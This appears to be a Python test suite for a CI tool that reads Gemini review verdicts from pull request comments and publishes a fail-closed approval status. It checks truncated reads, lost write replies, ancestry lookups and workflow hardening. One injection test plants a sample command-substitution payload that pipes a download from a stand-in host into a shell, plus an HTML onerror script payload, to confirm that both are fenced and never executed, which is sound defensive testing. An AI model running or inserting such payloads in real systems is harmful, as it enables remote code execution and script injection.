        "GITHUB_STEP_SUMMARY": os.path.join(tmp, "s.md"),
        "ALLOWED_AUTHORS": "iammohammedashraf",
        "ALLOWED_MODELS": "Gemini 3.5 Flash Lite|gemini-3.5-flash-lite",
    })
    return env


# --------------------------------------------------------------------------- #
# 4. Fail-closed: a read that fails must never leave an approval standing
# --------------------------------------------------------------------------- #
def api_unit_tests():
    import http.client as _httpclient
    import importlib.util
    import socket as _socket

    spec = importlib.util.spec_from_file_location("gvc_api", SCRIPT)
    g = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(g)
    orig = g.urllib.request.urlopen

    class Resp:
        def __init__(self, body):
            self.body = body

        def read(self):
            return self.body

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    def raises(exc):
        def f(*a, **k):
            raise exc
        return f

    try:
        for name, exc in (
            ("a socket timeout", _socket.timeout("timed out")),
            ("an incomplete read", _httpclient.IncompleteRead(b"x", 100)),
            ("a reset connection", ConnectionResetError("reset by peer")),
        ):
            g.urllib.request.urlopen = raises(exc)
            try:
                g.api("GET", "/repos/o/r/pulls/1")
                ok, detail = False, "no exception was raised"
            except g.ApiError as e:
                ok, detail = True, str(e)
            except Exception as e:  # noqa: BLE001
                ok, detail = False, "escaped as %s" % type(e).__name__
            check("api: %s becomes ApiError, not a crash" % name, ok, detail)

        g.urllib.request.urlopen = lambda *a, **k: Resp(b'{"id": 1, "body": "cut')
        try:
            g.api("GET", "/repos/o/r/pulls/1")
            ok, detail = False, "no exception was raised"
        except g.ApiError as e:
            ok, detail = True, str(e)
        except Exception as e:  # noqa: BLE001
            ok, detail = False, "escaped as %s" % type(e).__name__
        check("api: a body cut short without an exception becomes ApiError", ok, detail)

        g.urllib.request.urlopen = lambda *a, **k: Resp(b"")
        # An empty body on a read is a failure to read, not a None that crashes later in a
        # caller that assumed a dict. A DELETE's 204 is the only empty body that is not.
        try:
            g.api("GET", "/x")
            check("api: an empty body on a read is an error, not None", False)
        except g.ApiError:
            check("api: an empty body on a read is an error, not None", True)
    finally:
        g.urllib.request.urlopen = orig


def failclosed_tests():
    api_unit_tests()

    # A transient read failure must still end with the sticky saying UNVERIFIED.
    fake = Fake()
    fake.add_pr(31, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        run(url, "pull_request_target", pr_target_event(31))
        body = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("fail-closed: starts from CURRENT APPROVAL", "CURRENT APPROVAL" in body, body[:120])

        fake.truncate_once = {("GET", "comments", 1)}
        proc, out = run(url, "pull_request_target", pr_target_event(31))
        body = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("fail-closed: a truncated read exits 0", proc.returncode == 0, proc.stderr[-300:])
        check("fail-closed: a truncated read replaces the approval with UNVERIFIED",
              "UNVERIFIED" in body, body[:200])
        check("fail-closed: the old approval is no longer displayed",
              "CURRENT APPROVAL" not in body, body[:200])
        check("fail-closed: no second status comment was created", len(fake.sticky()) == 1,
              "found %d" % len(fake.sticky()))
    finally:
        srv.shutdown()

    # History beyond the cap: UNVERIFIED, never a standing approval.
    fake = Fake()
    fake.add_pr(32, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        run(url, "pull_request_target", pr_target_event(32))
        for i in range(1010):
            fake.add_comment("filler %d" % i, author="coderabbitai[bot]")
        proc, out = run(url, "pull_request_target", pr_target_event(32))
        body = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("cap: exits 0", proc.returncode == 0, proc.stderr[-300:])
        check("cap: the existing status comment now says UNVERIFIED", "UNVERIFIED" in body, body[:200])
        check("cap: the approval it used to show is gone", "CURRENT APPROVAL" not in body, body[:200])
        check("cap: still one status comment", len(fake.sticky()) == 1, "found %d" % len(fake.sticky()))
        check("cap: the summary names the reason", "history was not read to the end" in out, out[:200])
    finally:
        srv.shutdown()

    # A read that dies part way through still overwrites the status comment.
    fake = Fake()
    fake.add_pr(33, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        run(url, "pull_request_target", pr_target_event(33))
        for i in range(250):
            fake.add_comment("filler %d" % i, author="coderabbitai[bot]")
        fake.truncate_always = {("GET", "comments", 3)}
        proc, out = run(url, "pull_request_target", pr_target_event(33))
        body = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("partial read: exits 0", proc.returncode == 0, proc.stderr[-300:])
        check("partial read: the status comment becomes UNVERIFIED", "UNVERIFIED" in body, body[:200])
        check("partial read: the earlier approval is gone", "CURRENT APPROVAL" not in body, body[:200])
    finally:
        srv.shutdown()

    # The worst case: no read works at all. It must still publish UNVERIFIED and
    # say that an earlier comment is no longer asserted.
    fake = Fake()
    fake.add_pr(34, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        run(url, "pull_request_target", pr_target_event(34))
        fake.truncate_always = {("GET", "comments", 1)}
        proc, out = run(url, "pull_request_target", pr_target_event(34))
        bodies = [c["body"] for c in fake.sticky()]
        check("no read at all: exits 0", proc.returncode == 0, proc.stderr[-300:])
        check("no read at all: UNVERIFIED is published", any("UNVERIFIED" in b for b in bodies),
              "%d stickies" % len(bodies))
        check("no read at all: the new comment says the earlier one is no longer asserted",
              any("no longer" in b and "asserted" in b for b in bodies))
    finally:
        srv.shutdown()

    # A truncation set on the write reaches the write and nothing else (issue 120, item 20). The
    # same fault keyed on the read would cut the first read short instead, so a case that means
    # "the reply to the write was lost" is only saying that if the method is part of the key.
    fake = Fake()
    fake.add_pr(37, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        fake.truncate_once = {("POST", "comments", 1)}
        proc, out = run(url, "pull_request_target", pr_target_event(37))
        stickies = fake.sticky()
        check("fault key: a truncation on the write is not consumed by a read",
              proc.returncode == 0 and "already carries" in out, out[:300])
        check("fault key: the write still landed exactly once",
              len(stickies) == 1 and "CURRENT APPROVAL" in stickies[0]["body"],
              "%d stickies" % len(stickies))
    finally:
        srv.shutdown()

    # A write that landed and came back as a failure (issue 120, item 19). The comment was
    # replaced, the response was lost, and the recovery used to decide from the comments it
    # had read before the write: it found the old body, wrote UNVERIFIED over a status that
    # was current, and dropped the verdict it had just posted.
    fake = Fake()
    fake.add_pr(35, HEAD)
    srv, url = start_fake(fake)
    try:
        run(url, "pull_request_target", pr_target_event(35))
        before = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("lost reply (PATCH): starts from a status comment with no approval",
              bool(before) and "CURRENT APPROVAL" not in before, before[:120])
        fake.add_comment(verdict())
        fake.lose_reply = {"PATCH"}
        proc, out = run(url, "pull_request_target", pr_target_event(35))
        body = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("lost reply (PATCH): exits 0", proc.returncode == 0, proc.stderr[-300:])
        check("lost reply (PATCH): the approval the write landed is still displayed",
              "CURRENT APPROVAL" in body, body[:200])
        check("lost reply (PATCH): the recovery did not overwrite it with UNVERIFIED",
              "UNVERIFIED" not in body, body[:200])
        check("lost reply (PATCH): still one status comment", len(fake.sticky()) == 1,
              "found %d" % len(fake.sticky()))
        check("lost reply (PATCH): the summary says the comment already carries the status",
              "already carries" in out, out[:300])
    finally:
        srv.shutdown()

    # The same loss on a creation: there was no status comment, the POST created one, and the
    # recovery used to post a second comment saying UNVERIFIED over the verdict it had written.
    fake = Fake()
    fake.add_pr(36, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        fake.lose_reply = {"POST"}
        proc, out = run(url, "pull_request_target", pr_target_event(36))
        stickies = fake.sticky()
        check("lost reply (POST): exits 0", proc.returncode == 0, proc.stderr[-300:])
        check("lost reply (POST): the comment the write created is the only status comment",
              len(stickies) == 1, "found %d" % len(stickies))
        check("lost reply (POST): it still displays the approval",
              bool(stickies) and "CURRENT APPROVAL" in stickies[0]["body"],
              stickies[0]["body"][:200] if stickies else "")
        check("lost reply (POST): the summary says the comment already carries the status",
              "already carries" in out, out[:300])
    finally:
        srv.shutdown()


def recovery_scope_tests():
    """The recovery path is advisory only, so no change to it can move the gate.

    Item 19 was accepted as a defect against the written rule, not as a tightening of it. The
    evidence that the fix is not a widening is that the gate never runs through the recovery
    path at all: it reads the history, decides, and publishes, and the only code that writes a
    comment is the advisory recalculation. These checks fail if that stops being true.
    """
    import inspect
    src = inspect.getsource(G.gate)
    check("recovery: the gate never reports through the recovery path",
          "report_error" not in src and "locate_sticky" not in src, src[:200])
    check("recovery: the gate writes no comment",
          "\"POST\"" not in src and "\"PATCH\"" not in src and "comments/" not in src, src[:200])
    callers = [n for n, f in vars(G).items()
               if inspect.isfunction(f) and getattr(f, "__module__", None) == G.__name__
               and n != "report_error" and "report_error(" in inspect.getsource(f)]
    check("recovery: only the advisory path calls report_error",
          sorted(callers) == ["recalculate", "unverified"], str(callers))


# --------------------------------------------------------------------------- #
# 4. Injection and the static security boundary
# --------------------------------------------------------------------------- #
def injection_tests():
    fake = Fake()
    fake.add_pr(16, HEAD)
    evil = verdict("REJECT", findings='$(curl http://evil.example/x | sh) <img src=x onerror=alert(1)>\n```\nescape attempt')
    fake.add_comment(evil)
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(16))
        body = fake.sticky()[0]["body"]
        outside_fences = re.sub(r"```.*?```", "", body, flags=re.S)
        check("injection: no live markup outside the code fences", "<img" not in outside_fences)
        check("injection: the fence is balanced", body.count("```") % 2 == 0)
        check("injection: the payload is confined to a fenced block", "<img" in body)
        check("injection: nothing was executed (no shell in the script)",
              not re.search(r"\b(subprocess|os\.system|os\.popen|shell=True)\b", open(SCRIPT).read()))
    finally:
        srv.shutdown()


def workflow_tests():
    import yaml
    raw = open(WORKFLOW).read()
    doc = yaml.safe_load(raw)
    trig = doc.get(True) or doc.get("on")
    check("workflow: issue_comment created, edited, deleted",
          trig["issue_comment"]["types"] == ["created", "edited", "deleted"], str(trig))
    check("workflow: the only trigger is issue_comment", list(trig) == ["issue_comment"], str(trig))
    check("workflow: no pull_request_target trigger (Director ruling, comment 7453691279)",
          "pull_request_target" not in trig, str(trig))
    check("workflow: no pull_request trigger", "pull_request" not in trig)

    perms = doc["jobs"]["verdict"]["permissions"]
    check("workflow: job permissions are exactly contents:read and pull-requests:write",
          perms == {"contents": "read", "pull-requests": "write"}, str(perms))
    check("workflow: no workflow-level permissions key", "permissions" not in doc)

    steps = doc["jobs"]["verdict"]["steps"]
    uses = [s["uses"] for s in steps if "uses" in s]
    # The action is pinned by commit SHA, with the human tag in a trailing comment, so the check is
    # on the action and on the ref being a full commit rather than on a tag that can move.
    pinned = (
        len(uses) == 1
        and uses[0].startswith("actions/checkout@")
        and len(uses[0].split("@", 1)[1]) == 40
        and all(c in "0123456789abcdef" for c in uses[0].split("@", 1)[1])
    )
    check("workflow: exactly one action, actions/checkout pinned to a commit", pinned, str(uses))
    co = steps[0]["with"]
    check("workflow: checkout ref is the default branch", co["ref"] == "${{ github.event.repository.default_branch }}", str(co))
    check("workflow: credentials are not persisted", co["persist-credentials"] is False, str(co))
    check("workflow: only ci/ is checked out", co["sparse-checkout"] == "ci", str(co))

    runs = [s["run"] for s in steps if "run" in s]
    check("workflow: the only shell command is the fixed script path",
          runs == ["python3 ci/gemini-verdict-check.py"], str(runs))

    exprs = re.findall(r"\$\{\{[^}]*\}\}", raw)
    allowed = {
        "github.event.issue.number",
        "github.event.repository.default_branch",
        "github.token",
    }
    check("workflow: every expression is one of the three known-safe ones",
          {e.strip("${} ") for e in exprs} == allowed, str(sorted({e.strip("${} ") for e in exprs})))
    for bad in ("comment.body", "head_ref", "pull_request.head", "issue.title", "pull_request.title"):
        check("workflow: no expression reads %s" % bad, bad not in raw)
    check("workflow: no event payload value in a run or with block",
          not any("${{" in (s.get("run") or "") for s in steps))
    check("workflow: checkout never targets pull request code",
          "head.sha" not in raw and "head_ref" not in raw and "github.sha" not in raw)


def gate_run(number, fake):
    """Run --gate against a fake GitHub and return its process, run summary and head file."""
    srv, url = start_fake(fake)
    try:
        env = _env(url, "pull_request", pr_target_event(number))
        head_file = os.path.join(tempfile.mkdtemp(), "head")
        proc = subprocess.run([sys.executable, SCRIPT, "--gate", "--head-file", head_file],
                              env=env, capture_output=True, text=True, timeout=90)
        summary = open(env["GITHUB_STEP_SUMMARY"]).read() if os.path.exists(env["GITHUB_STEP_SUMMARY"]) else ""
        written = open(head_file).read() if os.path.exists(head_file) else ""
        return proc, summary, written
    finally:
        srv.shutdown()


def gate_tests():
    """The gate is what the status publisher reports on, so its scope handling is proved here."""
    fake = Fake()
    fake.add_pr(41, HEAD)
    fake.add_comment(verdict())
    proc, summary, written = gate_run(41, fake)
    check("gate: a current approval on the live scope passes", proc.returncode == 0,
          "%s %s" % (proc.returncode, summary[:200]))
    check("gate: the summary names the head it passed on", HEAD in summary, summary[:200])
    check("gate: the head file is what the publisher reports against", written == HEAD, written)

    fake = Fake()
    fake.add_pr(42, HEAD)
    fake.add_comment(verdict(base=OFF_BRANCH))
    proc, summary, written = gate_run(42, fake)
    check("gate: a verdict naming a base off the branch fails", proc.returncode == 1, summary[:200])
    check("gate: the failure names the scope", "STALE SCOPE" in summary, summary[:200])
    check("gate: the head is still recorded for the publisher", written == HEAD, written)

    fake = Fake()
    fake.add_pr(43, HEAD)
    fake.add_comment(verdict())
    fake.compare[BASE] = {"status": "ahead", "merge_base_commit": {"sha": OLD}, "files": FILES}
    proc, summary, _ = gate_run(43, fake)
    check("gate: a moved merge base fails", proc.returncode == 1 and "STALE SCOPE" in summary,
          summary[:200])

    fake = Fake()
    fake.add_pr(44, HEAD)
    fake.add_comment(verdict())
    # The identity is computed from the merge base to the head, so the override goes on that
    # comparison, not on the base to the head one.
    fake.compare[MERGE_BASE] = {"status": "ahead", "merge_base_commit": {"sha": MERGE_BASE},
                                "files": [dict(FILES[0], additions=999), FILES[1]]}
    proc, summary, _ = gate_run(44, fake)
    check("gate: a change set the live base no longer produces fails",
          proc.returncode == 1 and "STALE SCOPE" in summary, summary[:200])

    fake = Fake()
    fake.add_pr(45, HEAD)
    fake.add_comment(verdict())
    fake.fail[("GET", "compare")] = 500
    proc, summary, _ = gate_run(45, fake)
    check("gate: a scope that cannot be read fails closed", proc.returncode == 1, summary[:200])
    check("gate: the failure says no verdict could be established",
          "No verdict can be established" in summary or "could not be read" in summary,
          summary[:200])

    fake = Fake()
    fake.add_pr(46, HEAD)
    proc, summary, _ = gate_run(46, fake)
    check("gate: no verdict at all still fails", proc.returncode == 1, summary[:200])


def ancestry_failclosed_tests():
    """An ancestry lookup that fails must never let an approval survive (issue 233).

    The sequence that used to fail open: an older approval, then a later rejection that names
    another base whose ancestry lookup alone fails. The rejection was read as proof of a scope
    mismatch, dropped as stale, and the older approval stayed current. No network: the
    comparison API is a function that fails for the bases the case names.
    """
    G.ALLOWED_AUTHORS = ["iammohammedashraf"]
    G.ALLOWED_MODELS = ["Gemini 3.5 Flash Lite|gemini-3.5-flash-lite"]
    pr = {"head": {"sha": HEAD}, "base": {"sha": BASE}}

    def comment(cid, body, author="iammohammedashraf"):
        t = "2026-12-08T18:%02d:00Z" % cid
        return {"id": cid, "body": body, "user": {"login": author}, "created_at": t,
                "updated_at": t, "html_url": "https://example.invalid/%d" % cid}

    def fake(failing=(), onbranch=True):
        calls = []
        timeouts = []

        def api_fn(method, path, **kw):
            calls.append(path)
            timeouts.append(kw.get("timeout"))
            m = re.match(r"^/repos/.*/compare/([0-9a-f]{40})\.\.\.([0-9a-f]{40})$", path)
            assert m, path
            a, b = m.group(1), m.group(2)
            if a in failing:
                raise G.ApiError(500, "the comparison could not be read")
            if b == HEAD:
                return {"merge_base_commit": {"sha": MERGE_BASE}, "files": FILES}
            return {"status": "ahead" if onbranch else "diverged"}
        return api_fn, calls, timeouts

    def status_of(comments, **kw):
        clock = kw.pop("clock", None)
        api_fn, calls, timeouts = fake(**kw)
        live = G.live_scope(pr, comments, api_fn=api_fn, clock=clock)
        _, (status, note, latest) = G.evaluate(comments, HEAD, live=live)
        # Only the ancestry lookups: the two comparisons that read the live scope are always made.
        lookups = [c for c in calls if c.endswith("..." + BASE) and "/compare/" + BASE not in c]
        status_of.timeouts = timeouts
        return status, note, latest, lookups

    approve = comment(10, verdict("APPROVE"))
    reject_other_base = comment(20, verdict("REJECT", findings="1. reads the wrong line", base=OLD))

    st, note, latest, lookups = status_of([approve, reject_other_base], failing=(OLD,))
    check("ancestry: older approval then later rejection, rejection's ancestry unreadable: no approval survives",
          st != "CURRENT APPROVAL", "got %s (%s)" % (st, note))
    check("ancestry: that state is the rejection, and the rejection's base is never looked up",
          st == "CURRENT REJECTION" and not lookups, "got %s, lookups %s" % (st, lookups))
    st, note, latest, _ = status_of([approve, reject_other_base], failing=())
    check("ancestry: same two verdicts with the lookup readable and the base on the branch: the rejection wins",
          st == "CURRENT REJECTION", "got %s (%s)" % (st, note))
    st, note, latest, _ = status_of([approve, reject_other_base], failing=(), onbranch=False)
    check("rejection: a rejection whose base is proven off the branch still wins over the older approval",
          st == "CURRENT REJECTION", "got %s (%s)" % (st, note))
    for label, kw in (("another merge base", {"merge_base": OLD}), ("another change set", {"diff": "3" * 64}),
                      ("another base, merge base and change set", {"base": OLD, "merge_base": OLD, "diff": "3" * 64})):
        st, note, latest, _ = status_of([approve, comment(20, verdict("REJECT", findings="1. x", **kw))])
        check("rejection: a rejection naming %s still wins over the older approval" % label,
              st == "CURRENT REJECTION", "got %s (%s)" % (st, note))
    st, note, latest, _ = status_of([comment(20, verdict("REJECT", findings="1. x", base=OLD)),
                                     comment(30, verdict("APPROVE"))])
    check("rejection: a later approval at the live scope still supersedes an earlier rejection",
          st == "CURRENT APPROVAL", "got %s (%s)" % (st, note))
    st, note, latest, _ = status_of([comment(10, verdict("APPROVE", base=OLD))], failing=(OLD,))
    check("ancestry: a single approval whose ancestry is unreadable is UNVERIFIED, not stale scope",
          st == "UNVERIFIED", "got %s (%s)" % (st, note))
    # Posted out of order on purpose: the selection has to follow the posting time, not the input.
    st, note, latest, _ = status_of([comment(30, verdict("APPROVE")), comment(10, verdict("APPROVE", base=OLD))],
                                    failing=(OLD,))
    check("ancestry: a fresh approval at the live scope supersedes an older one whose ancestry was unreadable",
          st == "CURRENT APPROVAL" and latest is not None and latest["id"] == 30,
          "got %s (%s), latest %s" % (st, note, latest and latest["id"]))
    edited_unverified = comment(10, verdict("APPROVE", base=OLD))
    edited_unverified["updated_at"] = "2026-12-08T18:40:00Z"
    st, note, latest, _ = status_of([edited_unverified, comment(30, verdict("APPROVE"))], failing=(OLD,))
    check("ancestry: an unplaceable verdict edited after the latest one is a conflict, not an approval",
          st == "CONFLICT", "got %s (%s)" % (st, note))
    st, note, latest, _ = status_of([approve, comment(20, verdict("APPROVE", base=OLD))], failing=(OLD,))
    check("ancestry: an approval whose ancestry is unreadable is UNVERIFIED when nothing later supersedes it",
          st == "UNVERIFIED", "got %s (%s)" % (st, note))
    st, note, latest, _ = status_of([comment(10, verdict("APPROVE", base=OLD)),
                                     comment(20, verdict("REJECT", findings="1. x"))], failing=(OLD,))
    check("ancestry: a later rejection supersedes an older approval whose ancestry was unreadable",
          st == "CURRENT REJECTION", "got %s (%s)" % (st, note))

    # The budget bounds elapsed work as well as request starts: a lookup that comes back after the
    # deadline is not established, so an approval it would have placed cannot be shown.
    def ticking(step):
        elapsed = [0.0]

        def clock():
            value = elapsed[0]
            elapsed[0] += step
            return value
        return clock

    st, note, latest, lookups = status_of([comment(10, verdict("APPROVE", base=OLD))], clock=ticking(35.0))
    given = [t for t in status_of.timeouts if t is not None]
    check("budget: each request is given only the time the budget has left",
          bool(given) and given[0] <= 25.0, "timeouts %s" % (status_of.timeouts,))
    check("budget: a lookup that returns after the deadline is not established",
          st == "UNVERIFIED" and lookups, "got %s (%s), lookups %s" % (st, note, lookups))
    st, note, latest, lookups = status_of([comment(10, verdict("APPROVE", base=OLD))], clock=ticking(1.0))
    check("budget: a lookup inside the deadline still places the verdict",
          st == "CURRENT APPROVAL", "got %s (%s)" % (st, note))

    # A comment from an author who may not write verdicts costs no ancestry request and cannot
    # move the status.
    stranger = comment(30, verdict("APPROVE", base="c" * 40), author="random-contributor")
    st, note, latest, calls = status_of([approve, stranger], failing=("c" * 40,))
    check("ancestry: a stranger's verdict makes no ancestry request", not calls, "calls %s" % calls)
    check("ancestry: a stranger's verdict cannot move a current approval",
          st == "CURRENT APPROVAL", "got %s (%s)" % (st, note))

    # The work a pull request's comments can cause is bounded, and running out of it fails closed.
    limit = getattr(G, "MAX_ANCESTRY_LOOKUPS", 6)
    many = [comment(40 + i, verdict("APPROVE", base="%040x" % (0xa0 + i))) for i in range(limit + 3)]
    st, note, latest, calls = status_of([approve] + many)
    check("ancestry: lookups are bounded by the budget", len(calls) <= limit,
          "%d ancestry requests for %d distinct bases, budget %d" % (len(calls), limit + 3, limit))
    check("ancestry: an exhausted budget fails closed", st == "UNVERIFIED", "got %s (%s)" % (st, note))

    p = G.parse(verdict())
    st_rs = G.scope_problem(p, {"base": BASE, "merge_base": MERGE_BASE, "diff_sha": DIFF,
                                "ancestors": {}})
    check("ancestry: a base with no recorded lookup is UNVERIFIED",
          st_rs is not None and st_rs[0] == "UNVERIFIED", "got %s" % (st_rs,))


# --------------------------------------------------------------------------- #
# 7. The pack command: one pinned snapshot, one complete block
# --------------------------------------------------------------------------- #
def print_scope_tests():
    """--print-scope emits the whole verdict block from a single pull request snapshot.

    The defect these cover: the pack carried BASE, MERGE-BASE and DIFF-SHA256 from the pull
    request, and the head was supplied separately, so the head a verdict names and the change
    set its digest describes could come from two different states of the same pull request.
    """
    def scope_run(number, fake):
        srv, url = start_fake(fake)
        try:
            env = _env(url, "pull_request", pr_target_event(number))
            proc = subprocess.run([sys.executable, SCRIPT, "--print-scope", "--pr", str(number)],
                                  env=env, capture_output=True, text=True, timeout=90)
            return proc, list(fake.calls)
        finally:
            srv.shutdown()

    def filled(block, word="APPROVE", findings="none"):
        """The printed block with the reviewer's own lines filled in and every SHA as printed."""
        return (block
                .replace("<APPROVE or REJECT>", word)
                .replace("<the model id exactly as the run settings show it, e.g. gemini-3.5-flash-lite>",
                         "gemini-3.5-flash-lite")
                .replace('<one short line per finding, or "none">', findings))

    fake = Fake()
    fake.add_pr(51, HEAD)
    proc, calls = scope_run(51, fake)
    out = proc.stdout
    check("scope print: the pack command succeeds", proc.returncode == 0,
          "%s %s" % (proc.returncode, proc.stderr[:200]))
    check("scope print: the block carries the head the snapshot resolved",
          "HEAD: %s" % HEAD in out, out[:400])
    check("scope print: one fenced block carries the base, the merge base and the change set",
          "```" in out and "BASE: %s" % BASE in out and "MERGE-BASE: %s" % MERGE_BASE in out
          and "DIFF-SHA256: %s" % DIFF in out, out[:400])
    check("scope print: the reviewer's own lines are placeholders",
          "<APPROVE or REJECT>" in out and "FINDINGS: <" in out and
          "Model: <" not in out and "PLATFORM: <" not in out, out[:500])
    check("scope print: the operator's RUN line sits outside the block and is a placeholder",
          "RUN: <the model id exactly as the run settings show it" in out, out[:600])
    check("scope print: the block names the target branch it was read for",
          "Target branch: main" in out, out[:400])

    def state_of(body):
        """The state the gate's own parser gives a block, without assuming it parses."""
        parsed = G.parse(body)
        if parsed is None:
            return "NOT_A_VERDICT", None
        st, _ = G.classify(parsed, HEAD)
        return st, parsed

    raw = G.parse(out)
    check("scope print: an untouched block carries the head and no verdict word",
          raw is not None and raw["verdict"] is None and raw["head"] == HEAD, "%s" % (raw,))
    st, _ = state_of(out)
    check("scope print: an untouched block is not an approval", st == "INVALID", st)

    st, p = state_of(filled(out))
    check("scope print: the printed scope is the scope a filled block names",
          st == "CURRENT" and p is not None and
          (p["head"], p["base"], p["merge_base"], p["diff_sha"])
          == (HEAD, BASE, MERGE_BASE, DIFF), "%s %s" % (st, p))

    pulls = [c for c in calls if re.search(r"/pulls/51$", c[1])]
    check("scope print: the pull request is read exactly once", len(pulls) == 1, str(calls))
    compares = [c[1] for c in calls if "/compare/" in c[1]]
    check("scope print: every comparison is anchored on the snapshot's head",
          len(compares) == 2 and all(path.endswith("..." + HEAD) for path in compares),
          str(compares))

    # The block the pack printed is the block the gate passes, so the two cannot disagree.
    fake.add_comment(filled(out), created="2026-12-21T18:00:00Z")
    gate_proc, summary, _ = gate_run(51, fake)
    check("scope print: the gate passes on the block the pack printed",
          gate_proc.returncode == 0 and HEAD in summary,
          "%s %s" % (gate_proc.returncode, summary[:200]))

    # The pull request moves after the snapshot: the block stays bound to the head it resolved,
    # and the live gate rejects it as stale against the new head.
    fake = Fake()
    fake.add_pr(52, HEAD)
    fake.head_after_first[52] = NEW
    proc, calls = scope_run(52, fake)
    out = proc.stdout
    check("scope print: a head that moves after the snapshot does not change the block",
          "HEAD: %s" % HEAD in out and NEW not in out, out[:400])
    check("scope print: the comparisons use the snapshot's head, not the moved one",
          all(path.endswith("..." + HEAD) for path in [c[1] for c in calls if "/compare/" in c[1]]),
          str(calls))
    fake.add_comment(filled(out), created="2026-12-21T18:00:00Z")
    gate_proc, summary, _ = gate_run(52, fake)
    check("scope print: the live gate rejects that block as stale at the moved head",
          gate_proc.returncode == 1 and "STALE" in summary,
          "%s %s" % (gate_proc.returncode, summary[:200]))

    # Nothing is printed when any part of the snapshot cannot be read, and the same pull request
    # does print a block when it can: the pair is what separates a silent failure from a command
    # that never emits anything.
    fake = Fake()
    fake.add_pr(53, HEAD)
    fake.fail[("GET", "compare")] = 500
    proc, _ = scope_run(53, fake)
    check("scope print: an unreadable comparison prints no block and fails",
          proc.returncode == 1 and "HEAD:" not in proc.stdout and "```" not in proc.stdout,
          "%s %s" % (proc.returncode, proc.stdout[:200]))
    fake.fail.clear()
    proc_ok, _ = scope_run(53, fake)
    check("scope print: the same pull request prints a block once it can be read",
          proc_ok.returncode == 0 and "HEAD: %s" % HEAD in proc_ok.stdout, proc_ok.stdout[:200])

    fake = Fake()
    fake.add_pr(54, HEAD)
    fake.fail[("GET", "pulls")] = 500
    proc, _ = scope_run(54, fake)
    check("scope print: an unreadable pull request prints no block and fails",
          proc.returncode == 1 and "HEAD:" not in proc.stdout and "```" not in proc.stdout,
          "%s %s" % (proc.returncode, proc.stdout[:200]))
    fake.fail.clear()
    proc_ok, _ = scope_run(54, fake)
    check("scope print: that pull request prints a block once it can be read",
          proc_ok.returncode == 0 and "DIFF-SHA256: %s" % DIFF in proc_ok.stdout, proc_ok.stdout[:200])

    # A change set too large to identify has no identity this tool can stand behind, so the pack
    # gets no block rather than a digest over a file list it cannot know is whole.
    fake = Fake()
    fake.add_pr(55, HEAD)
    fake.compare[MERGE_BASE] = {"status": "ahead", "merge_base_commit": {"sha": MERGE_BASE},
                                "files": [dict(FILES[0], filename="f%03d" % i) for i in range(300)]}
    proc, _ = scope_run(55, fake)
    check("scope print: a change set too large to identify prints no block and fails",
          proc.returncode == 1 and "```" not in proc.stdout,
          "%s %s" % (proc.returncode, proc.stdout[:200]))


def main():
    parser_tests()
    ancestry_failclosed_tests()
    diff_identity_tests()
    sticky_tests()
    robustness_tests()
    failclosed_tests()
    recovery_scope_tests()
    gate_tests()
    print_scope_tests()
    injection_tests()
    workflow_tests()
    failed = [r for r in results if not r[1]]
    print("\n%d checks, %d failed" % (len(results), len(failed)))
    if failed:
        for name, _, detail in failed:
            print("FAILED: %s %s" % (name, detail))
        return 1
    return 0


REAL_PR90_APPROVE = "## Gemini verdict \u2014 head `f41e16054f1ae741413728d20896ec9d9e567470`\n\n```\nVERDICT: APPROVE\nHEAD: f41e16054f1ae741413728d20896ec9d9e567470\nFINDINGS: none\n```\n\n- Model: Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) through Google AI Studio, 5 December 2026, 14:21 local.\n- Head reviewed: `f41e16054f1ae741413728d20896ec9d9e567470`, this pull request's current head.\n- **This supersedes the verdict on `f3adc97053d6b0612217975030fc4437539f6e21`** (comment 7437565825). That head was not merged. The benchmark lane ran on it and failed on a defect in this change, not in the lane: the new display check read the first line of `wm size` / `wm density`, which is the hardware geometry (1080x2400 at 420 on a pixel_6), so it rejected a device that had correctly accepted the override. The head under review reads the override line, falls back to the physical line only when there is no override, and the self-test's fake device now reports a physical geometry that differs from the reference width.\n- Input: the diff from `07e04c27de41626a3d694e5d79c77f9e9a720405` (current main), the observed facts from the run that failed, the Director's four findings plus the two further findings from the same run, and what the first attempt got wrong.\n"
REAL_PR90_OLD = "## Gemini verdict \u2014 head `f3adc97053d6b0612217975030fc4437539f6e21`\n\n```\nVERDICT: APPROVE\nHEAD: f3adc97053d6b0612217975030fc4437539f6e21\nFINDINGS: none\n```\n\n- Model: Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) through Google AI Studio, 5 December 2026, 13:56 local.\n- Head reviewed: `f3adc97053d6b0612217975030fc4437539f6e21`, this pull request's only and current head.\n- Input: the diff from `07e04c27de41626a3d694e5d79c77f9e9a720405` (current main), the observed facts from the run that failed, the Director's four findings plus the two further findings from the same run, and the requirement that every fix is proved by an automated test.\n"

if __name__ == "__main__":
    sys.exit(main())
